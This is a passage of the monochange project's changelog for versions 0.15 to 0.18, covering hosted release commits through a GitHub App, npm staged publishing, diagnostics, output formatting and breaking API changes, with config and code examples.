_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #789](https://github.com/monochange/monochange/pull/789)

`--hosted-url` and `--oidc-audience` were accepted by `monochange step commit-release` but ignored, so a self-hosted app or a custom OIDC audience could only be set in `monochange.toml`. `--hosted-auth` on `monochange step open-release-request` rejected every value, including `oidc`, because the input declared no choices.

Both steps now resolve hosted settings in this order: step input (command-line flag or workflow `inputs`), then the `MONOCHANGE_HOSTED_URL` environment variable for the URL, then the step configuration, then the defaults (`https://monochange.dev` and an audience derived from its host). Empty values are ignored, so unset workflow inputs no longer shadow configuration, and an unknown `--hosted-auth` value fails instead of silently falling back.

```bash
monochange step open-release-request --backend hosted --hosted-auth oidc \
  --hosted-url https://release.example.com --oidc-audience release.example.com
```

Previously `monochange.toml` values took precedence over `MONOCHANGE_HOSTED_URL`; the environment variable now overrides the configured `hosted_url`, as its documentation described.

#### Print workspace-relative paths in `versions` output through symlinked roots

_Owner:_ Ifiok Jr. · _Introduced in:_ [098f464](https://github.com/monochange/monochange/commit/098f4642f3e0bc33f2f2e07f51c597de24ffcbfa)

`monochange versions` and `monochange versions sync` printed absolute manifest paths in their text output whenever the workspace root was reached through a symlink, because the renderer trimmed the root exactly as it was given instead of comparing normalized paths. On macOS every workspace checked out under a `/var/folders` temporary directory hit this, so file headings showed full paths such as `/private/var/folders/.../packages/version_mismatch/pubspec.yaml` instead of `packages/version_mismatch/pubspec.yaml`.

Path headings and skipped-ecosystem entries now relativize against the normalized root, so the text output stays workspace-relative no matter how the root path is spelled. The JSON output is unchanged.

#### Align text tables when names contain emoji or CJK characters

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #794](https://github.com/monochange/monochange/pull/794)

Text results measured column widths by counting characters, so a package or group id such as `🚀-launcher` or `docs-日本語` pushed every later column out of line. Widths are now measured in terminal columns with `unicode-width`, and previews of long lines are shortened by columns too, so wide names no longer split a character or overrun the limit.

`--progress-format ascii` (or `MONOCHANGE_PROGRESS_FORMAT=ascii`) now also keeps the result on stdout within ASCII. Headlines use the same symbols as the ASCII progress output (`+`, `!`, `x`, `-`), and the headline separator and truncated-list ellipsis become `-` and `...`:

```text
$ monochange next --progress-format ascii
+ Next versions - 3 packages

Packages
  core         0.1.1  patch
  docs-日本語  0.1.1  patch
  🚀-launcher  0.1.1  minor
```

- **Wire yarn.lock through release preparation.** The `monochange` crate reads and rewrites `yarn.lock` versioned files during release preparation, and `monochange_config` accepts `yarn.lock` as a typed npm-family versioned-file path so `monochange check` validates entries that target it. The npm CLI wrapper readme lists Yarn alongside npm, pnpm, and Bun. _Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #778](https://github.com/monochange/monochange/pull/778) · _Closed issues:_ [#772](https://github.com/monochange/monochange/issues/772)

<details>
<summary><strong>🔨 Refactor</strong></summary>

#### Load changesets without redundant canonicalization and re-parsing

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #793](https://github.com/monochange/monochange/pull/793)

Loading a changeset file rebuilt a `ChangesetLoadContext` that canonicalized the workspace root and every package manifest path — four `realpath` syscalls per package per file — so batch loading cost grew with packages × changesets. The context now canonicalizes the root once, resolves manifest paths with a `strip_prefix` fast path, and borrows configured change-type names instead of cloning them. Measured with the `cli_commands` benchmarks, changeset loading drops 84–96% across 5/20/50-package workspaces and `prepare_release` dry runs drop 6–44%.

Changeset parsing also stops allocating two full copies of every file for line-ending normalization (a `Cow` borrows LF-only text, the common case), validation no longer rebuilds the package and group lookups for every changeset file, and configured Cargo packages are discovered with one manifest read and parse instead of three.

#### Split the CLI step dispatcher into per-step handlers

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #793](https://github.com/monochange/monochange/pull/793)

`execute_cli_command_with_options` had grown into a 1,085-line function whose step loop inlined the body of all 20 `CliStepDefinition` variants — cognitive complexity 449 with nesting up to 16 levels, and monostyle reported it as the single largest readability penalty in the repository. Each variant now dispatches to a dedicated `execute_<step>_step` function that receives a shared `StepExecutionState`, so the dispatcher reads as a table and each step's logic is readable in isolation. Behavior is unchanged: the CLI test suite and all snapshots pass without modification.

The repository also adopted monostyle for readability scoring (`lint:monostyle` gates `lint:all` at an overall score of 75 via `monostyle.toml`) and applied monostyle's 5,063 formatter-safe whitespace autofixes across the workspace, lifting the repository-wide readability score from 81.4 to 89.8.

</details>

## [0.18.0](https://github.com/monochange/monochange/releases/tag/v0.18.0) (2026-10-08)

### 🚀 Feature

#### Add npm staged publishing with `publish.flow`

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #764](https://github.com/monochange/monochange/pull/764)

npm packages can now defer the moment a release goes live. Set `flow = "staged"` and release publishes run `npm stage publish` instead of `npm publish`, so a version waits in the npm staging queue until a maintainer approves it with 2FA (`npm stage approve <stage-id>` or the Staged Packages tab on npmjs.com). Staging needs no 2FA, so CI stays unattended while every release gains a human approval gate.

```toml
# Before: every release publish goes live immediately.
[ecosystems.npm.publish]
trusted_publishing = true

# After: CI stages token-free; a maintainer approves each release with 2FA.
[ecosystems.npm.publish]
trusted_publishing = true
flow = "staged"

# Opt a single package back into immediate publishes.
[package.legacy.publish]
flow = "direct"
```

Details:

- `flow` accepts `"direct"` (default, current behavior) or `"staged"` on `[ecosystems.npm.publish]` and `[package.<id>.publish]`; package values override ecosystem defaults like every other publish option. Other ecosystems reject `"staged"` at config load.
- Staged publishing composes with trusted publishing: the trusted-publisher workflow stages through OIDC and approval requires interactive 2FA that CI cannot supply. This survives a compromised CI context, which a direct trusted publish does not.
- Successful staged publishes report a `staged` status (not `published`) with a `staged` summary count, and publish resume treats them as complete. Staged versions are invisible to the registry version probe, so re-running before approval stages again instead of skipping.
- Placeholder publishing always stays direct, matching the existing rule that placeholder publishing ignores publish modes; a placeholder must register the package immediately.
- Requires npm CLI 11.15+ and Node 22.14+; pnpm workspaces stage through `pnpm stage publish` (pnpm 11.3+).
- Release records now carry `flow` on each package publication target, so the release decision stays auditable. Older release records without the field parse as `direct`. The release-record and config schema contracts advance to schema version `0.10` with a no-op migration edge from `0.9` (the optional field defaults to `direct`); the published `v0.9` schema assets stay frozen.

### 🐛 Fixed

#### Choose release-note streams by audience for every package type

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #762](https://github.com/monochange/monochange/pull/762)

Generated release-agent instructions and the bundled skill now require agents to read configured stream and type descriptions and inspect output destinations before writing changesets. Application packages can use developer types for deployment or CI changes and product types for visible behavior. Agents create separate notes for the same package only when both audiences need them, then preview and render each output for review.

Use `monochange subagents <target> --force` to refresh an existing generated agent definition. Review local edits before replacing it. Inspect each audience with `monochange notes --output <id> --target <package>`; notes with a selected stream still need human or agent review of their prose.

The website now retains operational notes in `app/developer-changelog.md` instead of putting them in its public feed. Its implicit default changelog remains disabled. A named default-stream output retains those entries alongside the existing website outputs:

```toml
[changelog.outputs.website_developer]
stream = "default"
targets = ["monochange_app"]
path = "app/developer-changelog.md"
format = "keep_a_changelog"
mode = "append"
```

## [0.17.1](https://github.com/monochange/monochange/releases/tag/v0.17.1) (2026-10-07)

### 🚀 Feature

#### Make versioned file templates field-aware and expose release streams

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #757](https://github.com/monochange/monochange/pull/757)

A `value_template` on a format-mode versioned file ignored its declared `fields` and replaced the first SemVer-looking text in the file, so a derived value such as an artifact digest could land in the wrong field, or the write could fail outright when the file carried no version at all. The template now writes into the explicit `fields` when `format` mode declares them:

```toml
[[package.program.versioned_files]]
path = "deploy/artifact.json"
format = "json"
fields = ["sha256"]
value_template = "{{ artifact_digest }}"
```

Separately, one owner declaring multiple `versioned_files` entries for the same path was silent even though the entries apply in declaration order and a divergent later entry can overwrite an earlier write. `monochange check` and `monochange step validate` now warn once per owner, with exact duplicates and cross-owner file sharing left alone because both are legitimate. Command steps can also gate on what a release rendered: `release.streams` and `release.outputs` list the prepared release's changelog streams and named outputs, so a deployment workflow can express `when = "{{ 'onchain' in release.streams }}"`.

## [0.17.0](https://github.com/monochange/monochange/releases/tag/v0.17.0) (2026-10-06)

### 🚀 Feature

#### Hosted release commits through the monochange GitHub App

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #373](https://github.com/monochange/monochange/pull/373)

`CommitRelease` and `OpenReleaseRequest` can now delegate their writes to the monochange app so the monochange GitHub App creates the release commit and the release pull request. A release PR built this way is committed by the bot identity, is verified by GitHub, triggers the repository's normal workflows, and satisfies verified-commit branch protection — without a personal access token.

Set `commit_backend = "hosted"` on `CommitRelease` and `backend = "hosted"` on `OpenReleaseRequest`:

```toml
[cli.release]
steps = [
	{ type = "PrepareRelease", name = "plan release", allow_empty_changesets = true },
	{ type = "CommitRelease", name = "create release commit", commit_backend = "hosted" },
	{ type = "OpenReleaseRequest", name = "create the pr", backend = "hosted" },
]
```

The local `git commit` path remains the default and is unchanged. The release is still computed in the workflow: monochange reads the prepared release files, resolves the target branch and the base commit, and posts a compact request to the app's `/api/release-commits` and `/api/release-requests` endpoints. The server verifies GitHub's OIDC token for the run (or the `MONOCHANGE_TOKEN` secret on CI systems without OIDC), mints a one-hour installation token, creates blobs/tree/commit through the Git Database API, guards against a branch that moved since preparation, and opens or updates the pull request under the bot identity.

New step inputs:

- `commit_backend` (`local` | `hosted`) — how the release commit is written.
- `hosted_auth` (`auto` | `oidc` | `token`) — how the hosted backend authenticates; `auto` prefers the GitHub Actions OIDC token and falls back to `MONOCHANGE_TOKEN`.
- `hosted_url` — the app base URL (default `https://monochange.dev`).
- `oidc_audience` — the audience required in the OIDC token (default: the hosted URL host).
- `backend` (`local` | `hosted`) on `OpenReleaseRequest` — how the pull request is published.

Workflows using the hosted backend need `permissions: id-token: write` for OIDC, or the `MONOCHANGE_TOKEN` secret as a fallback. A rerun whose branch moved fails with a conflict instead of overwriting newer work, and consumed changeset deletions travel in the same request as file updates.

##### Breaking change in `monochange_core`

`CliStepDefinition::CommitRelease` gained the fields `commit_backend`, `hosted_auth`, `hosted_url`, and `oidc_audience`; `CliStepDefinition::OpenReleaseRequest` gained `backend`, `hosted_auth`, and `hosted_url`. Every exhaustive struct literal for these variants must add the new fields — use `..Default::default()`-style struct update or the listed defaults:

```rust
// before
CliStepDefinition::CommitRelease { name: None, when: None, always_run: false, no_verify: false, update_release_json: false, stage_all: false, inputs: BTreeMap::new() }
// after
CliStepDefinition::CommitRelease { name: None, when: None, always_run: false, no_verify: false, update_release_json: false, stage_all: false, commit_backend: Default::default(), hosted_auth: Default::default(), hosted_url: None, oidc_audience: None, inputs: BTreeMap::new() }
```

Deserialization is unaffected: every new field has a serde default, so existing `monochange.toml` step tables keep parsing identically and the local backends remain the default behaviour.

### 🐛 Fixed

#### Use the coloured monochange identity in documentation

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #749](https://github.com/monochange/monochange/pull/749)

The README, crate documentation, and guide now use the selected flowing monochange mark in violet and indigo, with matching light and dark wordmarks. Square mark-only images keep the identity readable in organization avatars, Rust documentation navigation, and browser tabs.

Existing Rust documentation image URLs remain valid and receive the new artwork when this change reaches the default branch. No API, configuration, or release behavior changes.

- **Use short built-in commands in introductory documentation.** Start with `monochange discover` and `monochange preview` in the README and crate introduction. These existing commands accept the same options as their step forms; `preview` always runs without writing release files. _Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #752](https://github.com/monochange/monochange/pull/752)

## [0.16.0](https://github.com/monochange/monochange/releases/tag/v0.16.0) (2026-09-30)

### 🚀 Feature

#### Add a global `--verbose` flag

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #741](https://github.com/monochange/monochange/pull/741)

`--verbose` (`-v`) now works on every command. It shows complete lists instead of the first 20 entries, full command-step logs and changeset details, the timing of every phase of every step, and progress notes such as the verified release commit that was created or each package that was published. It replaces the `check`-only `--verbose` flag, so `monochange check --verbose` keeps working.

```bash
monochange --verbose run release --dry-run
```

`--verbose` does not enable maintainer tracing; `--log-level` still does.

#### Report failures and command step results as JSON

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #741](https://github.com/monochange/monochange/pull/741)

With `--progress-format json`, a failure is now a `diagnostic` event on stderr instead of human text, so the stream stays newline-delimited JSON:

```text
{"sequence":7,"event":"diagnostic","command":"release","dry_run":false,"code":"step.command_failed","summary":"command `cargo test` failed: exit status: 101","detail":"stderr (last 20 of 250 lines, full output above):\ntest a ... FAILED","context":{"command":"monochange run release","step":"[3/4] run tests"},"hints":["Fix the failure shown in the command output, then rerun."],"exit_code":1}
```

`--format json` output now includes a `commands` array describing each `Command` step: its `step` name, `id`, the `command` that ran, `status` (`succeeded`, or `skipped` for a dry run), `exit_code`, `stdout`, and `stderr`. The key is additive: release results keep their shape and gain a top-level `commands` field, and a workflow made only of `Command` steps prints `{"command", "dry_run", "commands"}` instead of text.

#### Keep classification reports specific to the pull request

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #743](https://github.com/monochange/monochange/pull/743)

- The report records the commits it compared in the new top-level `base_commit` and `head_commit` fields. Match `head_commit` with the pull request head to confirm a saved report is current; a changed `base_commit` shows the base branch moved since the report was built.
- Markdown and text reports list only findings the pull request produced under each package. A finding whose `comparisons` contain only `release` and `release_to_default` now appears under "Unreleased changes already on `<base>` (not part of this pull request)" and no longer counts toward the package's findings. The JSON `findings` array is unchanged, because the release floor still needs that evidence.
- `--base` is documented as the pull request's base branch. Pass it for a stacked pull request so the classifier does not attribute the parent branch's changes to the child:

```bash
monochange change classify --base origin/feature/parent --head "$PR_HEAD_SHA" --format json
```

The classification report contract advances to `schema_version` `0.4` with a frozen `classification.v0.4.schema.json`. The change is additive: readers of `0.3` reports keep working.

#### Make workflow progress readable in terminals and CI logs

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #741](https://github.com/monochange/monochange/pull/741)

Long release workflows were hard to follow: every step printed twice (`▶ [2/9] step` and `▶ [2/9] step — running command …`), a silent external command added a "still running" line every five seconds (70 lines for one six-minute step in the release pull request job), and single-step commands such as `monochange next` wrapped one step line in a command banner and footer.

Progress output now:

- lines step results up in a column and gives unnamed built-in steps readable labels (`calculate next versions` instead of `DisplayVersions`)
- shows the command a `Command` step runs as `$ <command>` under the step
- prints a banner and a `<command> completed in 7m 36s` summary only for multi-step commands
- marks dry-run `Command` steps as skipped instead of successful, because the command did not run
- shows a live elapsed timer on the interactive spinner, and in captured or CI logs notes a silent command after 30 seconds and then once a minute
- lists phase timings only for steps slower than one second
- folds each step's command output into a collapsible `::group::` when `GITHUB_ACTIONS=true`, and turns warnings and the final failure into `::warning`/`::error` annotations

```text
monochange › release · 3 steps
▶ [2/3] generate cargo lockfile
  $ cargo generate-lockfile
::group::[2/3] generate cargo lockfile · output
  │     Updating crates.io index
::endgroup::
✔ [2/3] generate cargo lockfile          937ms
```

`--progress-format json` events are unchanged, apart from heartbeat and warning timing.

#### Name release-record replays and format-specific default release titles

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #736](https://github.com/monochange/monochange/pull/736) · _Related issues:_ [#725](https://github.com/monochange/monochange/issues/725)

Provider releases (GitHub, GitLab, Gitea, Forgejo) published from a committed release record fell back to the bare tag name (`v0.22.0`) for the release title, because the record carried no rendered title and the manifest built from it blanked `rendered_title`. Release records now persist the title rendered at prepare time, and `build_release_manifest_from_record` replays it; records from schema v0.8 and earlier synthesize the built-in default title for the target's version format, dated from the record's `created_at`, instead of degrading to the tag name.

The built-in release title defaults are now format-specific:

- primary versioning renders `v{{ version }} ({{ date }})` — one release axis, so the title carries the tag-style version with the date;
- namespaced versioning renders `{{ id }} v{{ version }} ({{ date }})` — the owner is named because a workspace releases several axes at once.

Repositories that prefer another shape can set it explicitly on a package, a group, or workspace-wide:

```toml
[defaults]
release_title = "{{ id }} {{ version }} ({{ date }})"
```

`ReleaseRecordTarget` gains `rendered_title` and `rendered_changelog_title` (optional, empty-string defaults), which is a breaking change for struct literals; deserialize and serialize round-trips of existing records are unchanged. The release-record artifact schema advances to v0.9 with a no-op migration edge, so v0.8 records migrate unchanged.

The agent skill's configuration topic now documents the release title templates — the defaults per version format, the available variables, precedence, and the record replay — and `@monochange/skill` republishes that guidance.

#### Run workflow commands from `monochange.toml` at the top level and group the help by task

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #741](https://github.com/monochange/monochange/pull/741)

Commands defined as `[cli.<name>]` in `monochange.toml` now also run as `monochange <name>`, in addition to `monochange run <name>`. A built-in command keeps its name, so a workflow named like a built-in (for example `[cli.change]`) still runs through `monochange run change`. Prefer `monochange run <name>` in scripts: it keeps working if a later release adds a built-in command with the same name.

`monochange --help` now groups commands by task (release, workspace, change analysis, automation) and lists the workflow commands from `monochange.toml` in their own section, noting which ones need `monochange run`. The `next-versions` alias still works but is no longer listed next to `next`.

#### Show warnings without `--log-level`

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #741](https://github.com/monochange/monochange/pull/741)

Warnings raised with `tracing::warn!` were only visible with `--log-level`, so CI had to run `monochange --log-level=debug` to notice problems such as the release pull request silently falling back from a verified GitHub API commit to a regular git commit. monochange now prints every warning by default as one readable line with its details underneath, through the same stderr channel as progress, so it never splices into an active spinner:

```text
warning: could not create a verified release commit through the GitHub API; falling back to a regular git commit
  reason: GitHub API POST `/repos/acme/app/git/trees` failed: status 422
  commit: c686e78478ea2611d41e2d8521311a236f2a3470
```

Each distinct warning prints once per run. `--quiet` hides warnings, GitHub Actions receives them as `::warning` annotations, and `--progress-format json` emits a `warning` event with `message` and `fields`. `--log-level` still enables the full maintainer trace.

`monochange_config` (non-standard GitHub `[source]` host) and `monochange_graph` (a version group member missing from discovery) now report their warnings with `tracing::warn!` instead of `eprintln!`, so they respect `--quiet` and progress rendering. Embedders that relied on those lines reaching stderr without a tracing subscriber must install one. Routine internal messages ("ignoring stale prepared release artifact", a failed prepared-release cache save, and git failures that are already returned as errors) moved to `debug`.

### 📝 Changed

#### Explain command failures with specific codes, context, and hints

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #741](https://github.com/monochange/monochange/pull/741)

Failure output was hard to read and sometimes pointed at the wrong fix. Command-line typos rendered as `error[config.invalid]: error: unrecognized subcommand …` with a hint to check `monochange.toml`; source snippets were re-indented under `cause:` so their carets no longer lined up; a failed `Command` step printed its full output three times and was labelled `workspace.discovery_failed`; and a broken `monochange.toml` made `monochange run <name>` report `unexpected argument '<name>'` instead of the parse error.

Diagnostics now keep the greppable `error[<code>]: <summary>` first line, render multi-line causes and annotated source snippets as blocks, align `command`, `step`, and `path` context, and show workspace paths relative to the root:

```text
error[step.command_failed]: command `cargo test` failed: exit status: 101

    stderr (last 20 of 250 lines, full output above):
    test a ... FAILED

  command: monochange run release
  step:    [3/4] run tests
  help:    Fix the failure shown in the command output, then rerun. To reproduce it on its own, run the command directly from the workspace root.
```

Codes are more specific. Scripts that search CI logs for the old codes should update them:

| Failure                                       | Before                       | After                                   |
| --------------------------------------------- | ---------------------------- | --------------------------------------- |
| unknown command, flag, or value               | `config.invalid`             | `cli.usage`                             |
| failed `Command` step                         | `workspace.discovery_failed` | `step.command_failed`                   |
| missing git ref, shallow clone                | `workspace.discovery_failed` | `git.failed`                            |
| release record lookup                         | `workspace.discovery_failed` | `release.record_failed`                 |
| unknown package in a changeset or `--package` | `config.invalid`             | `config.unknown_package`                |
| `monochange.toml` syntax error                | `config.invalid`             | `config.parse_failed`                   |
| pre-rendered config validation                | `cli.diagnostic`             | `config.invalid` or `changeset.invalid` |

Other improvements:

- a command group without a subcommand, such as `monochange changeset`, explains that it needs one and lists them
- when `monochange.toml` cannot be loaded, its error is reported even for commands defined in that file
- a failed `Command` step repeats only the last 20 lines of each stream when its output already streamed live
- generic hints are omitted when the message already says what to do, and git failures suggest fetching full history and tags in CI
- `monochange affected --verify` keeps the real failure summary (such as uncovered packages) instead of reporting that changeset bumps underestimate API impact whenever any error exists

#### Lead text results with the outcome instead of a completion line

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #741](https://github.com/monochange/monochange/pull/741)

Text results started with ``command `<name>` completed`` and then listed raw fields: a comma-joined `released packages:` line, `- group sdk -> v1.1.0 (tag: true, release: true)`, every changed file, the same files again as the release commit's `tracked paths`, and the full stdout of every command step. The release pull request job printed more than 150 lines after its progress output.

Text results now open with a headline that answers the command's question, followed by titled sections with aligned columns. Long lists stop after 20 entries and point at `--format json`, which keeps the complete data. Colour is used only when stdout is an interactive terminal. The structure of `--format json` and `--format json-min` output is unchanged.

```bash
monochange preview
```

```text
• Release preview · 2 packages · dry-run, no files were changed

Releases
  sdk  v1.1.0  group · tag · release

Packages (2)
  workflow-app, workflow-core

Changed files (6)
  Cargo.toml
  …

Manifest  .monochange/local/release-manifest.json
```

The same treatment applies to:

- `monochange next`: configured package ids instead of record ids such as `cargo:crates/core/Cargo.toml`, with group members listed under their group
- `monochange check`: `✔ Checks passed` or `✖ Checks failed · 9 errors · 7 fixable`, findings grouped by relative file path and sorted by line, rule ids on their own line, and one `monochange check --fix` hint instead of four summaries
- `monochange discover`: ecosystems as a sorted table and warnings with relative paths
- `monochange diagnose`: a one-line preview of each changeset's details, an aligned targets table, and provenance on one line
- `monochange affected`: the policy verdict first, with duplicate warnings removed
- `monochange versions sync`: updates grouped by relative file, and `already in sync` instead of no output
- `monochange step validate`: `✔ Workspace validation passed`
- `monochange create`: `✔ Created changeset <path>`, or `Would create changeset <path>` with the rendered file for `--dry-run`
- release commits: the short SHA and subject with a tracked-path count, instead of every tracked path
- command step logs: each command's last output line, instead of its whole stdout
- `monochange step release-record`: the record's version, release targets, and how far the record commit is behind the requested ref
- `monochange step tag-release` and `monochange step retarget-release`: what happened to each tag, with short commit SHAs
- `monochange publish readiness`: `✔ Ready to publish` or `✖ Publishing is blocked`, with packages, trusted publishing, and publish order in aligned sections
- `monochange analyze`: the semantic changes per frame as a table, with package details as aligned fields
- `monochange migrate audit` and `monochange migrate release-records`: a verdict headline, then signals, recommendations, numbered next steps, or per-record schema changes
- `monochange lint list` and `monochange lint explain`: a count headline, then rules and presets with their category, maturity, and fixability

#### Make bare `monochange versions` read-only and exit with status 2 for usage errors

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #741](https://github.com/monochange/monochange/pull/741)

Bare `monochange versions` used to rewrite internal dependency constraints in package manifests, with only a deprecation warning. It is now a read-only check: it reports what `monochange versions sync` would change and never writes files. Run `monochange versions sync` to apply the changes.

```bash
monochange versions        # reports pending constraint updates, writes nothing
monochange versions sync   # writes them
```

Command-line usage errors (`error[cli.usage]`, such as an unknown command or flag, and `error[cli.json_required]`) now exit with status `2`, matching common CLI conventions, so scripts can tell a mistyped invocation from a failed release step, which still exits with `1`. Update scripts that expect `1` for usage errors.

### 🐛 Fixed

- **Resolve custom tag formats and prerelease baselines.** Resolve tag-based version baselines, analysis release references, and previous release titles using the owner's complete `version_format`. Custom prefixes, suffixes, ecosystem names, repeated version variables, and prerelease identifiers such as `dev.7` now match their own release tags and ignore unrelated primary tags. Select the highest matching SemVer independently of Git's tag sort order. _Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #738](https://github.com/monochange/monochange/pull/738)

#### Prepare releases from Deno JSONC manifests

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #738](https://github.com/monochange/monochange/pull/738)

Repositories using `deno.jsonc` can now initialize, validate, discover, and prepare releases with comments and trailing commas. Validation recognizes the discovered JSONC manifest instead of requiring a nonexistent `deno.json`; dependency synchronization retains the original comments and layout.

```sh
monochange init
monochange step validate
monochange prepare --dry-run
```

These commands now accept supported Deno JSONC manifests throughout the workflow. The Deno adapter also exposes `parse_manifest_contents(contents: &str) -> Result<serde_json::Value, serde_json::Error>` for callers that need the same comment and trailing-comma handling.

Malformed block comments and tokens split by comments are rejected instead of being silently accepted or joined into a different value.

#### Explain unsupported initializer ownership and workflow defaults

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #738](https://github.com/monochange/monochange/pull/738)

`monochange init` rejects multiple discovered package owners in one directory before writing configuration or provider workflows. Previously it could generate a starter configuration that immediately failed validation. Separate those packages into different directories or configure one release owner manually.

When packages in separate directories share a name, generated package IDs now remain unique even for three or more owners and avoid colliding with another package's native name. Existing available IDs are preserved; extra owners receive deterministic numeric suffixes.

`monochange populate` continues to preserve existing configuration. Its help and output now explain that this version provides no built-in CLI workflow defaults, instead of implying that workflow aliases were added. Define custom workflows under `[cli.<name>]`, or use the built-in `create`, `preview`, and `prepare` commands directly.

#### Keep `--format markdown` output free of terminal colours

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #741](https://github.com/monochange/monochange/pull/741)

`--format markdown` output coloured headings and code spans with ANSI escape codes when stdout was a terminal, so copying it into a pull request or file pasted escape codes. Markdown output is now always plain markdown.

`--format markdown` is also accepted by every command that offers `--format md`, such as `monochange affected` and `monochange step diagnose-changesets`, instead of failing with `invalid value 'markdown'`.

#### Report provider releases and issue comments that come from a release record

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #741](https://github.com/monochange/monochange/pull/741)

`monochange step publish-release --from-ref <ref>` and `monochange step comment-released-issues` read a committed release record instead of preparing a release. Their results were dropped: text output was only ``command `step publish-release` completed``, and `--format json` printed that same sentence instead of JSON, so `monochange step publish-release --from-ref HEAD --format json | jq` failed.

```bash
monochange step publish-release --from-ref HEAD --draft --format json
```

The command now prints the planned or created provider releases and issue comments:

```json
{
	"releases": [
		{
			"provider": "github",
			"repository": "acme/app",
			"target_id": "main",
			"tag_name": "v1.2.0",
			"name": "v1.2.0 (2026-09-30)",
			"draft": true
		}
	],
	"issue_comments": []
}
```

Each release entry carries the complete `SourceReleaseRequest` fields; the example omits some for brevity.

Text output lists them under `Provider releases` and `Issue comments`.

#### Protect existing files during skill installation

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #738](https://github.com/monochange/monochange/pull/738)

Skill installation checks the selected destination and every bundled document path for existing symbolic links before writing. Linked documents, linked subdirectories, and dangling links are rejected even with `--force`, preventing an installation from overwriting files outside the selected tree. Linked parent directories above an explicitly selected destination remain supported.

```sh
monochange skill install --dir .agents/skills/monochange --force
```

If a path inside this destination is linked, the command now reports that path and leaves the skill tree untouched. Choose a regular destination or deliberately remove the link before retrying.

#### Preserve explicit dependency rules during release preparation

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #738](https://github.com/monochange/monochange/pull/738)

Preparing a release now preserves configured dependency prefixes after native manifest synchronization, and lock commands see the final manifest contents. Dependency-only npm versioned entries leave the file's own version unchanged; scalar dependency fields still update their selected constraints.

```toml
[package.api]
path = "packages/api"
type = "npm"
versioned_files = [
	{ path = "packages/ui/constraints.json", type = "npm", name = "api", fields = ["dependencies"], prefix = "~" },
]
```

The explicit `name` refers to a configured package ID and resolves to that package's native dependency name. When `api` releases, this entry updates matching constraints using `~` while preserving `constraints.json`'s own version.

Library callers can use the additive `monochange_core::update_selected_json_manifest_text(contents, owner_version, fields, versioned_deps)` API to update only selected fields. Nested owner fields such as `metadata.version` still receive the owner version without implicitly changing the root `version`. The existing `update_json_manifest_text` API retains its implicit native-manifest root-version behavior.

## [0.15.0](https://github.com/monochange/monochange/releases/tag/v0.15.0) (2026-09-28)

### 💥 Breaking Change

#### Bound the release request body so it cannot outgrow the provider limit

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #729](https://github.com/monochange/monochange/pull/729) · _Closed issues:_ [#724](https://github.com/monochange/monochange/issues/724)

> **Breaking change:** `SourceChangeRequest` gained a required `body_truncation` field, so exhaustive struct literals no longer compile without it.
>
> Set it to `None` when you build a request by hand. The field is optional on the wire, so JSON written by an older version still deserializes, and provider request builders populate it for you.

```rust
let request = SourceChangeRequest {
	// ...
	body_truncation: None,
};
```

A release pull request that stayed open while changesets kept merging grew its body through the update call, which providers do not bound the way they bound the create call. GitHub then rejected the create call that replaces the pull request with `status 422` and `body is too long (maximum: 65536 characters)`, at step 5/5 and with no mention of a setting that fixes it.

Every provider now bounds the rendered body on both paths.

Three public changes in `monochange_core`:

```rust
// before
pub struct ProviderMergeRequestSettings {
	pub enabled: bool,
	pub branch_prefix: String,
	pub base: String,
	pub title: String,
	pub commit_subject: Option<String>,
	pub labels: Vec<String>,
	pub auto_merge: bool,
	pub verified_commits: bool,
}

// after
pub struct ProviderMergeRequestSettings {
	// ...
	pub body_style: ProviderPullRequestBodyStyle,
	pub max_body_chars: Option<usize>,
}

// New: how much of the release notes the request body carries.
pub enum ProviderPullRequestBodyStyle {
	Full,
	Summary,
}

// New helper, plus a per-provider default on `SourceProvider`.
let limit = settings.effective_max_body_chars(SourceProvider::GitHub); // Some(65_536)
```

`SourceChangeRequest` gained a `body_truncation: Option<SourceChangeRequestBodyTruncation>` field, so consumers of the JSON release request can see when and how much the body was shortened instead of inferring it from the length.

```rust
pub struct SourceChangeRequestBodyTruncation {
	pub max_chars: usize,
	pub original_chars: usize,
	pub dropped_entries: usize,
}
```

`monochange_hosting` gained `render_release_pull_request_body`, which returns the bounded body plus the truncation report, and `release_pull_request_body_for_source`, which applies the configured style and limit. `monochange_github` previously carried private copies of `release_pull_request_body` and `release_pull_request_branch` that were byte-identical to the shared versions; both now come from `monochange_hosting`, so the GitHub and non-GitHub renderers cannot drift apart again.

When GitHub rejects a create call for body length, the error now names the setting instead of only echoing the API payload:

```text
